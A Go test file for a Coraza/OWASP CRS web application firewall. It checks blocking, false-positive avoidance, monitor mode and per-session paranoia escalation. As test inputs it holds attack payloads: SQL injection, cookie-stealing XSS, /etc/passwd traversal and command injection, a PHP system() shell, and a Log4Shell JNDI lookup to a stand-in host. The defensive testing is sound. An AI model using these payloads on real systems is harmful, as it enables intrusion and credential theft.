package waf

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestCorazaCRSv4PL1DetectionZeroFPAndStreamingCap(t *testing.T) {
	eng, err := New(Config{
		Enabled:          true,
		ParanoiaLevel:    1,
		AnomalyThreshold: 5,
		Action:           "block",
	})
	if err != nil {
		t.Fatalf("coraza init failed: %v", err)
	}

	// 1. Confirmed OWASP attacks across SQLi, XSS, LFI, RCE, PHP, Java MUST be blocked in-process
	attacks := []struct {
		name   string
		method string
		uri    string
		ct     string
		body   string
	}{
		{"SQLi UNION", "GET", "/api/items?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", "", ""},
		{"XSS Script", "POST", "/api/comments", "application/json", `{"body":"<script>alert(document.cookie)</script>"}`},
		{"LFI /etc/passwd", "GET", "/files?f=../../../../etc/passwd", "", ""},
		{"RCE shell cmd", "GET", "/api/ping?host=8.8.8.8;cat%20/etc/passwd", "", ""},
		{"PHP injection", "POST", "/api/form", "application/x-www-form-urlencoded", "x=<?php system($_GET['c']); ?>"},
		{"Log4Shell JNDI", "GET", "/api/search?q=${jndi:ldap://evil.invalid/a}", "", ""},
		{"GraphQL SQLi inside variables", "POST", "/graphql", "application/json", `{"query":"query Q($u: String!) { user(name: $u) { id } }","variables":{"u":"admin' UNION SELECT 1,password FROM users--"}}`},
	}
	for _, tc := range attacks {
		req := httptest.NewRequest(tc.method, "http://api.example.com"+tc.uri, nil)
		req.Host = "api.example.com"
		if tc.ct != "" {
			req.Header.Set("Content-Type", tc.ct)
		}
		ev := eng.EvaluateRequest(req, "203.0.113.5", tc.uri, []byte(tc.body), true)
		if !ev.Interrupted || !strings.HasPrefix(ev.RuleID, "crs-") {
			t.Fatalf("CRS v4 PL1 missed %s: got %+v", tc.name, ev)
		}
	}

	// 2. Hard benign edge cases MUST have 0% FP at PL1 (apostrophes, GraphQL, JSON+JWT, English prose)
	benign := []struct {
		name   string
		method string
		uri    string
		ct     string
		body   string
	}{
		{"Apostrophe name", "GET", "/api/users?search=O'Brien", "", ""},
		{"GraphQL query", "POST", "/graphql", "application/json", `{"query":"query GetUser($id: ID!) { user(id: $id) { id name email } }","variables":{"id":"42"}}`},
		{"Nested JSON+JWT", "POST", "/api/orders", "application/json", `{"customer":"McDonald's","note":"Please select the best shipping option from the list","items":[{"sku":"ABC-123","qty":2}]}`},
		{"Truncated 128KB prefix of 1.5MB valid JSON", "POST", "/api/upload", "application/json", `{"data":"` + strings.Repeat("hello_world_", 10000)},
	}
	for _, tc := range benign {
		req := httptest.NewRequest(tc.method, "http://api.example.com"+tc.uri, nil)
		req.Host = "api.example.com"
		if tc.ct != "" {
			req.Header.Set("Content-Type", tc.ct)
		}
		fullyBuf := !strings.Contains(tc.name, "Truncated")
		ev := eng.EvaluateRequest(req, "203.0.113.9", tc.uri, []byte(tc.body), fullyBuf)
		if ev.Interrupted {
			t.Fatalf("CRS v4 PL1 FALSE POSITIVE on %s: %+v", tc.name, ev)
		}
	}

	// 3. Monitor mode detects without interrupting
	monEng, err := New(Config{Enabled: true, ParanoiaLevel: 1, AnomalyThreshold: 5, Action: "monitor"})
	if err != nil {
		t.Fatalf("monitor init failed: %v", err)
	}
	reqMon := httptest.NewRequest(http.MethodGet, "http://api.example.com/q?x=1%20UNION%20SELECT%201,2,3--", nil)
	reqMon.Host = "api.example.com"
	evMon := monEng.EvaluateRequest(reqMon, "203.0.113.10", "/q?x=1%20UNION%20SELECT%201,2,3--", nil, true)
	if evMon.Interrupted || !evMon.Matched || evMon.Action != "monitor" {
		t.Fatalf("expected non-blocking monitor match, got %+v", evMon)
	}
}

func TestCorazaAdaptivePerSessionParanoiaEscalation(t *testing.T) {
	eng, err := New(Config{
		Enabled:          true,
		ParanoiaLevel:    1,
		AdaptivePL:       true,
		MaxAdaptivePL:    3,
		AnomalyThreshold: 5,
		Action:           "block",
	})
	if err != nil {
		t.Fatalf("adaptive coraza init failed: %v", err)
	}

	// Clean session stays at PL1 => 0% FP on benign prose
	cleanReq := httptest.NewRequest(http.MethodGet, "http://api.example.com/search?q=O'Brien", nil)
	cleanReq.Host = "api.example.com"
	if pl := eng.ActiveParanoiaLevel("svc", "198.51.100.1"); pl != 1 {
		t.Fatalf("expected clean session at PL1, got %d", pl)
	}
	evClean := eng.EvaluateRequestForSession(cleanReq, "svc", "198.51.100.1", "198.51.100.1", "/search?q=O'Brien", nil, true)
	if evClean.Interrupted || evClean.ParanoiaLevel != 1 {
		t.Fatalf("expected benign request allowed at PL1, got %+v", evClean)
	}

	// Escalate attacker session (e.g. from ML anomaly / BOLA / probe burst) -> PL2, then repeated signals -> PL3
	pl2, inc1 := eng.EscalateSession("svc", "198.51.100.99", "ml_anomaly", 1)
	if !inc1 || pl2 != 2 {
		t.Fatalf("expected escalation to PL2, got pl=%d inc=%v", pl2, inc1)
	}
	pl3, inc2 := eng.EscalateSession("svc", "198.51.100.99", "repeated_bola", 2)
	if !inc2 || pl3 != 3 {
		t.Fatalf("expected escalation to PL3 on repeated alerts, got pl=%d inc=%v", pl3, inc2)
	}

	// A PL2/PL3 obfuscated probe caught when session is elevated
	probeReq := httptest.NewRequest(http.MethodGet, "http://api.example.com/q?x=1'+or+'1'='1", nil)
	probeReq.Host = "api.example.com"
	evEsc := eng.EvaluateRequestForSession(probeReq, "svc", "198.51.100.99", "198.51.100.99", "/q?x=1'+or+'1'='1", nil, true)
	if !evEsc.Interrupted || evEsc.ParanoiaLevel != 3 || !evEsc.HighConfidence {
		t.Fatalf("expected escalated PL3 high-confidence block, got %+v", evEsc)
	}

	// Clean sibling session remains unaffected at PL1!
	if pl := eng.ActiveParanoiaLevel("svc", "198.51.100.1"); pl != 1 {
		t.Fatalf("clean session must remain at PL1, got %d", pl)
	}

	// 401/403/404 probe burst auto-escalates another attacker to PL2
	for i := 0; i < 5; i++ {
		eng.ObserveResponseStatus("svc", "198.51.100.77", 404)
	}
	if pl := eng.ActiveParanoiaLevel("svc", "198.51.100.77"); pl != 2 {
		t.Fatalf("expected 5x 404 probes to escalate to PL2, got %d", pl)
	}
	if len(eng.ActiveEscalations(10)) < 2 {
		t.Fatalf("expected >=2 active escalated sessions")
	}
}
